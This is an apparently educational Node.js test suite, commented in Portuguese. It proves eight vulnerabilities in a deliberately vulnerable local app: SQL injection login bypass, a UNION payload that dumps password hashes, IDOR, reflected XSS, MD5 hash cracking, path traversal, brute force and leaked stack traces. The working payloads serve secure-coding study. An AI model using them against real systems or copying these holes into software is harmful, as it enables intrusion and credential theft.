'use strict';

/**
 * Provas de conceito: cada teste executa um ataque contra a versão
 * VULNERÁVEL e só passa se o ataque funcionar.
 */

const { describe, it, before, after } = require('node:test');
const assert = require('node:assert/strict');
const { createHash } = require('node:crypto');
const { createApp } = require('../src/vulnerable/app');
const { startServer } = require('./helpers');

const md5 = (s) => createHash('md5').update(s).digest('hex');
const UNION_PAYLOAD = "x' UNION SELECT username, password_hash FROM users--";

describe('Versão vulnerável — ataques funcionam', () => {
  let api;
  before(async () => (api = await startServer(createApp)));
  after(() => api.close());

  it('VULN-01 SQL Injection no login: entra como admin sem senha', async () => {
    const res = await api.request('POST', '/login', { body: { username: "admin'--", password: 'errada' } });
    assert.equal(res.status, 200);
    assert.equal(res.json.user.username, 'admin');
    assert.equal(res.json.user.role, 'admin');
  });

  it('VULN-02 SQL Injection (UNION) na busca: vaza usuários e hashes', async () => {
    const res = await api.request('GET', `/search?q=${encodeURIComponent(UNION_PAYLOAD)}`);
    assert.equal(res.status, 200);
    const admin = res.json.find((row) => row.id === 'admin');
    assert.ok(admin, 'linha do admin presente no resultado');
    assert.match(admin.title, /^[a-f0-9]{32}$/);
  });

  it('VULN-03 IDOR: Alice lê a nota particular do Bob', async () => {
    const token = await api.login('alice', 'alice-senha-forte');
    const res = await api.request('GET', '/notes/4', { token });
    assert.equal(res.status, 200);
    assert.equal(res.json.owner_id, 3); // nota do Bob
    assert.match(res.json.body, /particular do Bob/);
  });

  it('VULN-04 XSS refletido: script injetado volta intacto no HTML', async () => {
    const payload = '<script>alert(document.cookie)</script>';
    const res = await api.request('GET', `/greet?name=${encodeURIComponent(payload)}`);
    assert.equal(res.status, 200);
    assert.ok(res.text.includes(payload));
    assert.equal(res.headers.get('content-security-policy'), null);
  });

  it('VULN-05 senhas em MD5 sem salt são quebradas por dicionário; senha fraca é aceita', async () => {
    const dump = await api.request('GET', `/search?q=${encodeURIComponent(UNION_PAYLOAD)}`);
    const adminHash = dump.json.find((row) => row.id === 'admin').title;
    const cracked = ['123456', 'password', 'admin', 'admin123'].find((p) => md5(p) === adminHash);
    assert.equal(cracked, 'admin123');

    const weak = await api.request('POST', '/register', { body: { username: 'fraco', password: '1' } });
    assert.equal(weak.status, 201);
  });

  it('VULN-06 Path Traversal: lê arquivo fora da pasta permitida', async () => {
    const res = await api.request('GET', `/files?name=${encodeURIComponent('../package.json')}`);
    assert.equal(res.status, 200);
    assert.match(res.json.content, /"name": "secure-code-review-node"/);
  });

  it('VULN-07 força bruta: 20 tentativas erradas e nenhum bloqueio', async () => {
    for (let i = 0; i < 20; i++) {
      const res = await api.request('POST', '/login', { body: { username: 'alice', password: `chute-${i}` } });
      assert.equal(res.status, 401);
    }
    assert.ok(await api.login('alice', 'alice-senha-forte'), 'conta continua acessível ao atacante');
  });

  it('VULN-08 erro interno exposto: SQL e stack trace chegam ao cliente', async () => {
    const res = await api.request('GET', `/search?q=${encodeURIComponent("'")}`);
    assert.equal(res.status, 500);
    assert.ok(res.json.stack, 'stack trace exposto');
    assert.match(res.json.error, /unrecognized token|syntax error/i);
  });
});
